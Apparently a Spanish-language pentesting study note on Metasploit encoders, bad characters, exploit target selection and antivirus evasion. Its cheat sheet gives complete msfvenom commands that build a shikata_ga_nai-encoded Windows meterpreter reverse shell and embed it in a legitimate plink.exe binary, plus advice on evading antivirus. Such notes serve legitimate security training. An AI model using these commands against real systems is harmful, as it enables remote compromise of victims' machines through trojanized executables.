---
tags:
  - metasploit
  - payloads
  - evasion
---
## Conceptos Clave (TL;DR)

* Los **encoders** reescriben el payload para eliminar "bad characters" y, de forma limitada, evadir firmas antivirus simples; históricamente el más usado es `shikata_ga_nai` (x86/polimórfico).
* El encoding **no es cifrado ni evasión moderna**: los AV actuales detectan plantillas conocidas; para evasión real se usan encoders + plantillas (`-x`) o frameworks externos.
* Los **targets** de un exploit definen la variante del objetivo (versión de SO, idioma, arquitectura); elegir el target correcto es clave para que el exploit funcione.
* `show targets` lista las variantes soportadas; `set TARGET <id>` selecciona la adecuada según la enumeración.

## Herramientas Clave

* **msfvenom -e / -b**: Selección de encoder y bad chars.
* **show encoders / show targets**: Dentro de msfconsole.

## Metodología Paso a Paso

### Fase 1: Identificar bad characters
Determinar qué bytes rompen el payload en el contexto (p.ej. `\x00` en strings C) para excluirlos con `-b`.

### Fase 2: Codificar el payload
Aplicar un encoder compatible con la arquitectura, con varias iteraciones si hace falta, y opcionalmente embeberlo en un ejecutable legítimo.

### Fase 3: Seleccionar target del exploit
Tras enumerar la versión exacta del servicio/SO, fijar el `TARGET` correspondiente antes de lanzar el exploit.

## Cheat Sheet de Comandos

```bash
# Listar encoders disponibles
msfvenom --list encoders

# Generar payload codificado evitando null bytes
msfvenom -p windows/meterpreter/reverse_tcp LHOST=<IP> LPORT=443 \
  -e x86/shikata_ga_nai -i 10 -b '\x00\x0a\x0d' -f exe -o shell.exe

# Embeber en un ejecutable legítimo como plantilla
msfvenom -p windows/meterpreter/reverse_tcp LHOST=<IP> LPORT=443 \
  -x /usr/share/windows-binaries/plink.exe -k -e x86/shikata_ga_nai -f exe -o plink_evil.exe

# Dentro de un exploit (msfconsole)
show targets
set TARGET 2
show encoders         # encoders compatibles con el payload actual
set ENCODER x86/shikata_ga_nai
```

## "Gotchas" y Troubleshooting

* **Encoding ≠ bypass AV**: `shikata_ga_nai` ya está firmado por los AV; no confiar en él para evasión real, solo para bad chars. Para evadir, combinar con `-x`, cifrado o herramientas dedicadas.
* **-b bad chars**: Si el payload falla silenciosamente, casi siempre es por un bad char no excluido; identificarlos con un patrón y excluirlos.
* **Target equivocado**: Un exploit con el `TARGET` por defecto puede fallar o tumbar el servicio; elegir según versión/idioma/arquitectura reales.
* **Iteraciones**: Más `-i` no mejora la evasión moderna y puede inflar/romper el payload; usar con criterio.
